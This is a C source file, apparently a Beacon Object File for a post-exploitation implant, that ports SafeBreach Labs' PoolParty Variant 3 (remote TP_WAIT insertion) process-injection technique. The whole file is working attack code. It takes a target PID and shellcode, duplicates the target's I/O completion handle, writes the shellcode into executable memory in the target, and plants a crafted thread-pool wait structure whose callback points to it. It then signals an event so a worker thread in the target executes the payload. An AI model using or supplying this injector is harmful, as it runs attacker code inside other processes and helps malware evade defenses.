/*
 * Variant_3.c — PoolParty Variant 3: Remote TP_WAIT Insertion.
 * C BOF port of SafeBreach Labs' PoolParty (Alon Leviev, BSD 3-Clause).
 *
 * Creates a local TP_WAIT template, maps its struct + TP_DIRECT into target
 * memory, associates the local wait packet with target pool IOCP and an event,
 * then signals the event so a target worker thread executes shellcode.
 */
#include <windows.h>
#include "PoolPartyBof.h"

WINBASEAPI PFULL_TP_WAIT WINAPI KERNEL32$CreateThreadpoolWait(PTP_WAIT_CALLBACK pfnti, PVOID pv, PTP_CALLBACK_ENVIRON pcbe);
WINBASEAPI HANDLE WINAPI KERNEL32$CreateEventW(LPSECURITY_ATTRIBUTES lpEventAttributes, WINBOOL bManualReset, WINBOOL bInitialState, LPCWSTR lpName);
WINBASEAPI BOOL WINAPI KERNEL32$SetEvent(HANDLE hEvent);
WINBASEAPI BOOL WINAPI KERNEL32$CloseHandle(HANDLE hObject);

typedef NTSTATUS (NTAPI* _ZwAssociateWaitCompletionPacket_t)(HANDLE, HANDLE, HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR, PBOOLEAN);

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    m_dwTargetPid = BeaconDataInt(&parser);
    m_cShellcode = BeaconDataExtract(&parser, &m_szShellcodeSize);
    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V3 (Remote TP_WAIT insertion) pid=%d sc=%dB", m_dwTargetPid, m_szShellcodeSize);

    m_p_hTargetPid = GetTargetProcessHandle();
    if (!m_p_hTargetPid) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	OpenProcess failed"); return; }
    HANDLE hIocp = HijackProcessHandle((PWSTR)L"IoCompletion\0", m_p_hTargetPid, IO_COMPLETION_ALL_ACCESS);
    if (!hIocp) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Could not duplicate IoCompletion handle"); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    m_ShellcodeAddress = KERNEL32$VirtualAllocEx(m_p_hTargetPid, NULL, m_szShellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m_ShellcodeAddress) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Alloc shellcode failed"); KERNEL32$CloseHandle(hIocp); KERNEL32$CloseHandle(m_p_hTargetPid); return; }
    if (!WriteShellcode()) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	WriteShellcode failed"); KERNEL32$CloseHandle(hIocp); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    PFULL_TP_WAIT pTpWait = (PFULL_TP_WAIT)KERNEL32$CreateThreadpoolWait((PTP_WAIT_CALLBACK)(ULONG_PTR)m_ShellcodeAddress, NULL, NULL);
    if (!pTpWait || !pTpWait->WaitPkt) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	CreateThreadpoolWait failed"); KERNEL32$CloseHandle(hIocp); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    pTpWait->Direct.Callback = m_ShellcodeAddress;

    LPVOID pRemoteTpWait = KERNEL32$VirtualAllocEx(m_p_hTargetPid, NULL, sizeof(FULL_TP_WAIT), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    LPVOID pRemoteTpDirect = KERNEL32$VirtualAllocEx(m_p_hTargetPid, NULL, sizeof(TP_DIRECT), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteTpWait || !pRemoteTpDirect) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Alloc remote TP_WAIT/DIRECT failed"); KERNEL32$CloseHandle(hIocp); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    SIZE_T nw = 0;
    KERNEL32$WriteProcessMemory(m_p_hTargetPid, pRemoteTpWait, pTpWait, sizeof(FULL_TP_WAIT), &nw);
    KERNEL32$WriteProcessMemory(m_p_hTargetPid, pRemoteTpDirect, &pTpWait->Direct, sizeof(TP_DIRECT), &nw);

    HANDLE hEvent = KERNEL32$CreateEventW(NULL, FALSE, FALSE, L"PoolPartyEvent");
    if (!hEvent) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	CreateEvent failed"); KERNEL32$CloseHandle(hIocp); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    _ZwAssociateWaitCompletionPacket_t zwAssoc = (_ZwAssociateWaitCompletionPacket_t)(ULONG_PTR)GetProcAddress(GetModuleHandleA("ntdll.dll"), "ZwAssociateWaitCompletionPacket");
    if (zwAssoc) {
        NTSTATUS st = zwAssoc(pTpWait->WaitPkt, hIocp, hEvent, pRemoteTpDirect, pRemoteTpWait, 0, 0, NULL);
        BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	ZwAssociateWaitCompletionPacket status=%lx", (unsigned long)st);
        int se = KERNEL32$SetEvent(hEvent);
        BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V3 event signaled=%d", se);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	ZwAssociateWaitCompletionPacket missing");
    }
    /* Give target worker a moment to dequeue, then close local handles (remote blocks stay alive). */
    Sleep(500);
    KERNEL32$CloseHandle(hEvent);
    KERNEL32$CloseHandle(hIocp);
    KERNEL32$CloseHandle(m_p_hTargetPid);
    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V3 completed.");
}
